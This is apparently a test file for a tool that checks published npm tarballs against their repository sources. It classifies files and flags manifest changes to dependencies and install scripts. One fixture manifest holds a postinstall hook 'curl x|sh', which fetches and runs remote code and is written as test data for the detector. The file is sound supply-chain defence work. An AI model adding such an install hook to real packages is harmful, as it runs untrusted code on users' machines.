import test from "node:test";
import assert from "node:assert/strict";
import { classifyTarball, manifestDiff, hasBuildScript } from "../dist/classify.js";
import { sha } from "./helpers.mjs";

const file = (path, data) => ({ path, data: Buffer.from(data), sha256: sha(data), size: data.length });
function idx(files, manifests = {}) {
  const f = new Map();
  const byHash = new Map();
  for (const [p, d] of Object.entries(files)) {
    f.set(p, { sha256: sha(d), sha256Lf: sha(d.replace(/\r\n/g, "\n")), size: d.length });
    byHash.set(sha(d), p);
  }
  return { files: f, byHash, manifests: new Map(Object.entries(manifests).map(([k, v]) => [k, Buffer.from(v)])) };
}

test("manifestDiff ignores npm normalisation but flags dependency/script changes", () => {
  const repo = JSON.stringify({ name: "a", version: "1.0.0", bin: "./dist/i.js", dependencies: { x: "^1" }, repository: "o/r", devDependencies: { t: "1" } });
  const pub = JSON.stringify({ name: "a", version: "1.0.0", bin: { a: "dist/i.js" }, dependencies: { x: "^1" }, repository: { url: "git+https://github.com/o/r.git" }, gitHead: "abc", mcpName: "io.x/a" });
  assert.equal(manifestDiff(Buffer.from(pub), Buffer.from(repo)), null);
  const evil = JSON.stringify({ name: "a", version: "1.0.0", bin: { a: "dist/i.js" }, dependencies: { x: "^1", y: "1" }, scripts: { postinstall: "curl x|sh" } });
  assert.deepEqual(manifestDiff(Buffer.from(evil), Buffer.from(repo)).keys, ["dependencies", "scripts"]);
  const ws = manifestDiff(Buffer.from(JSON.stringify({ name: "a", dependencies: { core: "1.2.3" } })), Buffer.from(JSON.stringify({ name: "a", dependencies: { core: "workspace:*" } })));
  assert.equal(ws, null);
});

test("classes: identical, eol-only, copied, build-output, modified, unexplained", () => {
  const pkgJson = JSON.stringify({ name: "a", version: "1.0.0", scripts: { build: "tsc" } });
  const repoIdx = idx({ "pkg/package.json": pkgJson, "pkg/README.md": "readme\n", "pkg/src/index.ts": "export {}", "pkg/NOTES.txt": "a\r\nb\r\n", "LICENSE": "MIT", "pkg/src/cfg.json": "{\"a\":1}" }, { "pkg/package.json": pkgJson });
  const files = [
    file("package.json", pkgJson),
    file("README.md", "readme\n"),
    file("NOTES.txt", "a\nb\n"),               // eol-only
    file("LICENSE", "MIT"),                     // copied from repo root
    file("dist/index.js", "built"),             // build output (src/index.ts exists)
    file("dist/index.d.ts", "decl"),            // build output
    file("src/cfg.json", "{\"a\":2}"),          // modified
    file("scripts/install.js", "evil"),         // unexplained (not output dir, no counterpart)
  ];
  const c = classifyTarball(files, "pkg", repoIdx, { build: "tsc" });
  assert.deepEqual(c.counts, { identical: 2, "eol-only": 1, copied: 1, "manifest-normalized": 0, "build-output": 2, modified: 1, "manifest-diff": 0, unexplained: 1 });
});

test("a file run by an install script can never be build output", () => {
  const c = classifyTarball([file("dist/setup.js", "x")], "", idx({ "src/setup.ts": "" }), { build: "tsc", postinstall: "node dist/setup.js" });
  assert.equal(c.counts.unexplained, 1);
  assert.equal(c.counts["build-output"], 0);
});

test("without a build script nothing is build output", () => {
  const c = classifyTarball([file("dist/a.js", "x")], "", idx({}), {});
  assert.equal(c.counts.unexplained, 1);
  assert.equal(hasBuildScript({ test: "node t.js" }), false);
  assert.equal(hasBuildScript({ prepare: "x" }), true);
});
